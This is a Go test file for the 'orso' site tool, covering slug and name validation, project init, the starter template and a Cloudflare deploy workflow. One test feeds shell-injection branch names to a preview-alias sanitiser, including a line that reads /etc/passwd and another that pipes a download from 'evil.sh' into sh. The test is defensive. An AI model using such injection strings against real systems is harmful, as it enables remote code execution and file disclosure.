package projects

// Ports of the #[cfg(test)] units in src/projects/{mod,http,init}.rs and of
// tests/projects/template_deploy.rs.

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

func TestSlugifyCases(t *testing.T) {
	for in, want := range map[string]string{"My Cool Site!": "my-cool-site", "  --a__b--  ": "a-b", "../../etc": "etc", "日本語": ""} {
		if got := Slugify(in); got != want {
			t.Errorf("Slugify(%q) = %q, want %q", in, got, want)
		}
	}
	if len(Slugify(strings.Repeat("a", 200))) > maxSlugLen {
		t.Fatal("slug too long")
	}
}

func TestNameValidation(t *testing.T) {
	if got := must(ValidateName("  Hi  ")); got != "Hi" {
		t.Fatal(got)
	}
	for _, bad := range []string{"   ", "a\nb", strings.Repeat("x", MaxNameLen+1)} {
		if _, err := ValidateName(bad); err == nil {
			t.Errorf("%q accepted", bad)
		}
	}
}

func TestInstallRunsConfiguredCommand(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "orso.json"), []byte(`{"install":"touch installed"}`), 0o644)
	os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"name":"site"}`), 0o644)
	if err := install(dir, fakeSettings{}, "", nil); err != nil {
		t.Fatal(err)
	}
	if !isFile(filepath.Join(dir, "installed")) {
		t.Fatal("install command did not run")
	}
	os.WriteFile(filepath.Join(dir, "orso.json"), []byte(`{"install":"exit 3"}`), 0o644)
	if err := install(dir, fakeSettings{}, "", nil); err == nil || !strings.HasPrefix(err.Error(), "exit 3 failed") {
		t.Fatal(err)
	}
}

func TestIDValidity(t *testing.T) {
	if !isValidID("my-site-2") {
		t.Fatal("rejected a valid id")
	}
	for _, bad := range []string{"", "-x", ".orso", "a/b", "A", "a b", ".."} {
		if isValidID(bad) {
			t.Errorf("%q accepted", bad)
		}
	}
}

func TestConfirmFlagParsing(t *testing.T) {
	if !hasConfirm("confirm=true") || !hasConfirm("a=b&confirm=true") {
		t.Fatal("confirm not seen")
	}
	for _, bad := range []string{"", "confirm=false", "confirm", "confirm=truex", "xconfirm=true"} {
		if hasConfirm(bad) {
			t.Errorf("%q", bad)
		}
	}
}

// --- init.rs ---

func TestInitWritesSkillsAndSettingsNoIntegration(t *testing.T) {
	tmp := t.TempDir()
	msg := must(Init(tmp, false, testAssets(t), fakeSettings{}))
	if exists(filepath.Join(tmp, "integrations")) {
		t.Fatal("init vendored an integration")
	}
	for _, name := range BundledSkillNames {
		for _, tree := range siteSkillTrees {
			if !isFile(filepath.Join(tmp, tree, name, "SKILL.md")) {
				t.Errorf("missing %s/%s", tree, name)
			}
		}
	}
	settings := string(must(os.ReadFile(filepath.Join(tmp, "orso.yml"))))
	if !strings.HasPrefix(settings, YAMLSchemaComment) || exists(filepath.Join(tmp, "orso.json")) {
		t.Fatal(settings)
	}
	if shipped := must(os.ReadFile(filepath.Join(tmp, SchemaPath))); string(shipped) != string(testAssets(t).Schema) {
		t.Fatal("schema differs")
	}
	if !strings.Contains(settings, DefaultInstall) {
		t.Errorf("settings lack the install command")
	}
	for _, want := range []string{SchemaPath, ".agents/skills/frontend-design/"} {
		if !strings.Contains(msg, want) {
			t.Errorf("message lacks %q", want)
		}
	}
}

// F5.2: init writes no dev key (the daemon picks the command) and does not tell the user to add orso().
func TestInitWritesNoDevKeyAndTellsNobodyToAddOrso(t *testing.T) {
	tmp := t.TempDir()
	msg := must(Init(tmp, false, testAssets(t), fakeSettings{}))
	// No dev key: the daemon picks the command from the project (F1.2-F1.4).
	written, err := os.ReadFile(filepath.Join(tmp, "orso.yml"))
	if err != nil {
		t.Fatal(err)
	}
	var v map[string]any
	if err := yaml.Unmarshal(written, &v); err != nil {
		t.Fatal(err)
	}
	if _, ok := v["dev"]; ok {
		t.Errorf("orso init wrote a dev key:\n%s", written)
	}
	if _, ok := v["install"]; !ok {
		t.Errorf("orso init wrote no starter settings:\n%s", written)
	}
	for _, gone := range []string{"orso()", "integrations/orso", "astro.config"} {
		if strings.Contains(msg, gone) {
			t.Errorf("message still mentions %q:\n%s", gone, msg)
		}
	}
}

func TestStarterSettingsIncludeContentPostsInBothFormats(t *testing.T) {
	var y, j map[string]any
	if err := yaml.Unmarshal([]byte(StarterSettings("orso.yml")), &y); err != nil {
		t.Fatal(err)
	}
	if err := yaml.Unmarshal([]byte(StarterSettings("orso.json")), &j); err != nil {
		t.Fatal(err)
	}
	if _, ok := y["$schema"]; ok {
		t.Fatal("YAML points at the schema with a comment")
	}
	if j["$schema"] != SchemaRef {
		t.Fatal(j["$schema"])
	}
	posts := y["content"].([]any)[0].(map[string]any)
	if posts["name"] != "posts" || posts["preview"] != "/posts/{slug}/" ||
		!reflect.DeepEqual(posts["view"].(map[string]any)["fields"], []any{"title", "date"}) {
		t.Fatal(posts)
	}
	delete(j, "$schema")
	if !reflect.DeepEqual(y, j) {
		t.Fatalf("formats differ:\n%v\n%v", y, j)
	}
	if !strings.HasPrefix(StarterSettings("orso.json"), "{\n  \"$schema\"") {
		t.Fatal("$schema must come first")
	}
}

func TestInitWritesSkillsUnderOrsoJSONRoot(t *testing.T) {
	tmp := t.TempDir()
	site := filepath.Join(tmp, "site")
	os.MkdirAll(site, 0o755)
	os.WriteFile(filepath.Join(site, "astro.config.mjs"), []byte("export default {};\n"), 0o644)
	os.WriteFile(filepath.Join(tmp, "orso.json"), []byte("{\n  \"root\": \"site\",\n  \"installDir\": \"site\"\n}\n"), 0o644)
	keep := filepath.Join(site, ".agents/skills/seo")
	os.MkdirAll(keep, 0o755)
	os.WriteFile(filepath.Join(keep, "SKILL.md"), []byte("# keep\n"), 0o644)

	msg := must(Init(tmp, false, testAssets(t), fakeSettings{}))
	if !strings.Contains(msg, "kept existing") || !strings.Contains(msg, "site/.agents/skills/frontend-design/") {
		t.Fatal(msg)
	}
	for _, name := range BundledSkillNames {
		if !isFile(filepath.Join(site, ".agents/skills", name, "SKILL.md")) {
			t.Errorf("missing %s", name)
		}
	}
	if string(must(os.ReadFile(filepath.Join(keep, "SKILL.md")))) != "# keep\n" {
		t.Fatal("sibling skill touched")
	}
}

func TestInitHonorsRootBeforeAstroConfigExists(t *testing.T) {
	tmp := t.TempDir()
	site := filepath.Join(tmp, "web")
	os.MkdirAll(site, 0o755)
	os.WriteFile(filepath.Join(tmp, "orso.json"), []byte(`{"root":"web"}`+"\n"), 0o644)
	must(Init(tmp, false, testAssets(t), fakeSettings{}))
	if !isFile(filepath.Join(site, ".agents/skills/frontend-design-saas/SKILL.md")) {
		t.Fatal("not vendored under root")
	}
}

func TestInitPreservesOrsoYmlWithoutForce(t *testing.T) {
	tmp := t.TempDir()
	must(Init(tmp, false, testAssets(t), fakeSettings{}))
	custom := "# mine\ninstall: pnpm install\n"
	os.WriteFile(filepath.Join(tmp, "orso.yml"), []byte(custom), 0o644)
	msg := must(Init(tmp, false, testAssets(t), fakeSettings{}))
	if string(must(os.ReadFile(filepath.Join(tmp, "orso.yml")))) != custom || !strings.Contains(msg, "kept existing") {
		t.Fatal(msg)
	}
}

func TestInitForceReplacesOrsoJSON(t *testing.T) {
	tmp := t.TempDir()
	os.WriteFile(filepath.Join(tmp, "orso.json"), []byte(`{"install":"x"}`+"\n"), 0o644)
	must(Init(tmp, true, testAssets(t), fakeSettings{}))
	settings := string(must(os.ReadFile(filepath.Join(tmp, "orso.json"))))
	if !strings.Contains(settings, DefaultInstall) || strings.Contains(settings, `"x"`) {
		t.Fatal(settings)
	}
	if exists(filepath.Join(tmp, "orso.yml")) {
		t.Fatal("a project on orso.json keeps it")
	}
}

func TestInitRejectsMissingDir(t *testing.T) {
	_, err := Init(filepath.Join(t.TempDir(), "nope"), false, testAssets(t), fakeSettings{})
	if err == nil || !strings.Contains(err.Error(), "nope") {
		t.Fatal(err)
	}
}

// F5.1: the starter describes its content in orso.yml and carries no orso code.
func TestStarterTemplateDescribesContentInOrsoYmlWithoutTheIntegration(t *testing.T) {
	raw, err := os.ReadFile(filepath.Join(template, "orso.yml"))
	if err != nil {
		t.Fatal("the starter has no orso.yml: ", err)
	}
	// One starter: the template's orso.yml is what `orso init` writes, less the schema comment
	// (a new project has no schemas/ folder for it to point at), plus the template's own dev
	// command (F5.3 of the framework templates spec), which init leaves to the daemon.
	const dev = "dev: npm run dev -- --port {port} --host {host} --ignore-lock\n"
	if want := strings.TrimPrefix(StarterSettings("orso.yml"), YAMLSchemaComment+"\n"); strings.Replace(string(raw), dev, "", 1) != want {
		t.Fatalf("templates/astro-starter/orso.yml differs from StarterSettings(\"orso.yml\"):\n%s", raw)
	}
	if exists(filepath.Join(template, "integrations")) {
		t.Fatal("template ships integrations/")
	}
	if cfg := string(must(os.ReadFile(filepath.Join(template, "astro.config.mjs")))); strings.Contains(cfg, "orso") {
		t.Fatalf("astro.config.mjs mentions orso:\n%s", cfg)
	}
}

// F6.2: a new site gets the template and skills only, nothing vendored from an integration.
func TestANewSiteHasOrsoYmlAndNoIntegration(t *testing.T) {
	tmp := t.TempDir()
	info, err := openReg(t, tmp, false).Create("site")
	if err != nil {
		t.Fatal(err)
	}
	dest := filepath.Join(tmp, info.ID)
	if !isFile(filepath.Join(dest, "orso.yml")) || exists(filepath.Join(dest, "integrations")) {
		t.Fatal("orso.yml missing or integrations/ present")
	}
	for _, stale := range []string{"scripts/orso-content.mjs", "scripts/orso-content.test.mjs", "src/content-schemas.mjs",
		"src/content/collections.js", "node_modules", "dist", ".astro"} {
		if exists(filepath.Join(dest, stale)) {
			t.Errorf("a new site has %s", stale)
		}
	}
}

// --- tests/projects/template_deploy.rs ---

const template = repoRoot + "/templates/astro-starter"

func workflow(t *testing.T) string {
	return string(must(os.ReadFile(filepath.Join(template, ".github/workflows/deploy.yml"))))
}

func previewAlias(t *testing.T, raw string) string {
	t.Helper()
	out, err := exec.Command("bash", filepath.Join(template, ".github/scripts/preview-alias.sh"), raw, "astro-starter").Output()
	if err != nil {
		t.Fatalf("preview-alias.sh %q: %v", raw, err)
	}
	return strings.TrimRight(string(out), "\n")
}

// assertValidAlias: a letter first, then [a-z0-9-], no trailing '-', and
// <alias>-astro-starter within one 63-character DNS label.
func assertValidAlias(t *testing.T, raw, alias string) {
	t.Helper()
	ok := alias != "" && alias[0] >= 'a' && alias[0] <= 'z' && !strings.HasSuffix(alias, "-") &&
		len(alias)+1+len("astro-starter") <= 63
	for _, c := range alias {
		ok = ok && (c >= 'a' && c <= 'z' || c >= '0' && c <= '9' || c == '-')
	}
	if !ok {
		t.Errorf("%q -> %q", raw, alias)
	}
}

func TestPreviewAliasFollowsTheBranchName(t *testing.T) {
	for raw, want := range map[string]string{"content/launch-week": "content-launch-week", "Fix_1.2": "fix-1-2", "123-start": "b-123-start"} {
		if got := previewAlias(t, raw); got != want {
			t.Errorf("%q -> %q, want %q", raw, got, want)
		}
	}
}

func TestLongBranchesAreCutToFitAndStayDistinct(t *testing.T) {
	a := previewAlias(t, "content/"+strings.Repeat("x", 80)+"a")
	b := previewAlias(t, "content/"+strings.Repeat("x", 80)+"b")
	assertValidAlias(t, "long a", a)
	assertValidAlias(t, "long b", b)
	if a == b {
		t.Fatal("aliases collide")
	}
}

func TestPreviewAliasNeutralisesShellMetacharacters(t *testing.T) {
	for _, evil := range []string{"x$(cat${IFS}/etc/passwd)", "x`id`", "a;curl${IFS}evil.sh|sh", "a\"b'c&&d", "", "---"} {
		assertValidAlias(t, evil, previewAlias(t, evil))
	}
}

func TestDeployCommandsUseTheSanitisedAliasNotTheRawHeadRef(t *testing.T) {
	wf := workflow(t)
	var commands []string
	for _, l := range strings.Split(wf, "\n") {
		if strings.HasPrefix(strings.TrimLeft(l, " \t"), "command:") {
			commands = append(commands, l)
		}
	}
	if len(commands) != 2 {
		t.Fatal(commands)
	}
	preview, deploy := "", false
	for _, c := range commands {
		if strings.Contains(c, "head_ref") || strings.Contains(c, "ref_name") {
			t.Error(c)
		}
		if strings.Contains(c, "versions upload") {
			preview = c
		}
		deploy = deploy || strings.HasPrefix(strings.TrimLeft(c, " \t"), "command: deploy ")
	}
	if !strings.Contains(preview, `--preview-alias="${{ steps.alias.outputs.name }}"`) || !deploy {
		t.Fatal(commands)
	}
	if !strings.Contains(wf, ".github/scripts/preview-alias.sh") || strings.Contains(wf, "pages deploy") {
		t.Fatal("workflow")
	}
}

func TestPRPreviewsCheckOutTheHeadSHATheyRecordTheDeploymentFor(t *testing.T) {
	wf := workflow(t)
	if !strings.Contains(wf, "ref: ${{ github.event.pull_request.head.sha || github.sha }}") ||
		!strings.Contains(wf, "ref: context.payload.pull_request.head.sha") {
		t.Fatal("checkout must build the PR head, not the merge commit")
	}
}

// workflowJob is the part of a deploy.yml job the tests read.
type workflowJob struct {
	Name    string            `yaml:"name"`
	Needs   string            `yaml:"needs"`
	If      string            `yaml:"if"`
	Outputs map[string]string `yaml:"outputs"`
	Steps   []struct {
		ID  string            `yaml:"id"`
		Env map[string]string `yaml:"env"`
		Run string            `yaml:"run"`
	} `yaml:"steps"`
}

// secretsCheck runs the job the deploy job waits on, as GitHub would with only these secrets set:
// its log, and the "ready" output the deploy job reads.
func secretsCheck(t *testing.T, secrets ...string) (log, ready string) {
	t.Helper()
	var wf struct {
		Jobs map[string]workflowJob `yaml:"jobs"`
	}
	if err := yaml.Unmarshal([]byte(workflow(t)), &wf); err != nil {
		t.Fatal(err)
	}
	deploy := wf.Jobs["deploy"]
	check, ok := wf.Jobs[deploy.Needs]
	if !ok || deploy.If != "needs."+deploy.Needs+".outputs.ready == 'true'" {
		t.Fatalf("the deploy job doesn't wait for a secrets check: needs %q, if %q", deploy.Needs, deploy.If)
	}
	if len(check.Steps) != 1 || check.Outputs["ready"] != "${{ steps."+check.Steps[0].ID+".outputs.ready }}" {
		t.Fatalf("the check's answer isn't its one step's: %+v", check)
	}
	// It runs on every push to main; a fork's pull request must not reach the secrets.
	if check.If != "github.event_name != 'pull_request' || github.event.pull_request.head.repo.full_name == github.repository" {
		t.Fatalf("the secrets check runs if %q", check.If)
	}
	// orso reads a check named like these as a deploy (wails/github isDeployCheck), so this
	// job passing would read as "live".
	for _, word := range []string{"deploy", "pages", "publish", "release"} {
		if strings.Contains(strings.ToLower(deploy.Needs+check.Name), word) {
			t.Errorf("the secrets check is named like a deploy: %q", deploy.Needs+check.Name)
		}
	}
	if deploy.Name != "" && !strings.Contains(strings.ToLower(deploy.Name), "deploy") {
		t.Errorf("orso can't tell the deploy job by its name: %q", deploy.Name)
	}
	output := filepath.Join(t.TempDir(), "output")
	cmd := exec.Command("bash", "-e", "-c", check.Steps[0].Run)
	cmd.Env = append(os.Environ(), "GITHUB_OUTPUT="+output)
	for name, expr := range check.Steps[0].Env {
		secret, ok := strings.CutPrefix(expr, "${{ secrets.")
		secret, isSet := strings.CutSuffix(secret, " != '' }}")
		if !ok || !isSet {
			t.Fatalf("env %s: %q", name, expr)
		}
		cmd.Env = append(cmd.Env, fmt.Sprintf("%s=%t", name, slices.Contains(secrets, secret)))
	}
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("the check failed, so the run would be red: %v\n%s", err, out)
	}
	answer, _ := os.ReadFile(output)
	_, ready, _ = strings.Cut(strings.TrimSpace(string(answer)), "ready=")
	return string(out), ready
}

// F3.1: without both Cloudflare secrets the deploy job is skipped, and a notice names what's missing.
func TestDeployIsSkippedWithANoticeNamingTheMissingSecrets(t *testing.T) {
	const token, account = "CLOUDFLARE_API_TOKEN", "CLOUDFLARE_ACCOUNT_ID"
	for _, c := range []struct{ set, missing []string }{
		{nil, []string{token, account}},
		{[]string{token}, []string{account}},
		{[]string{account}, []string{token}},
	} {
		log, ready := secretsCheck(t, c.set...)
		if ready == "true" {
			t.Errorf("deploys with only %v set", c.set)
		}
		if !strings.HasPrefix(log, "::notice ") || strings.Count(log, "\n") != 1 {
			t.Errorf("want one notice line with %v set: %q", c.set, log)
		}
		for _, name := range []string{token, account} {
			if got, want := strings.Contains(log, name), slices.Contains(c.missing, name); got != want {
				t.Errorf("with %v set, notice names %s: %v, want %v: %q", c.set, name, got, want, log)
			}
		}
	}
}

// F3.2: with both secrets the deploy job runs, and there's nothing to say.
func TestDeployRunsWhenBothCloudflareSecretsAreSet(t *testing.T) {
	log, ready := secretsCheck(t, "CLOUDFLARE_API_TOKEN", "CLOUDFLARE_ACCOUNT_ID")
	if ready != "true" || log != "" {
		t.Fatalf("ready %q, log %q", ready, log)
	}
	// Production and preview both still get them.
	for _, input := range []string{"apiToken: ${{ secrets.CLOUDFLARE_API_TOKEN }}", "accountId: ${{ secrets.CLOUDFLARE_ACCOUNT_ID }}"} {
		if n := strings.Count(workflow(t), input); n != 2 {
			t.Errorf("%d deploy steps have %q, want 2", n, input)
		}
	}
}
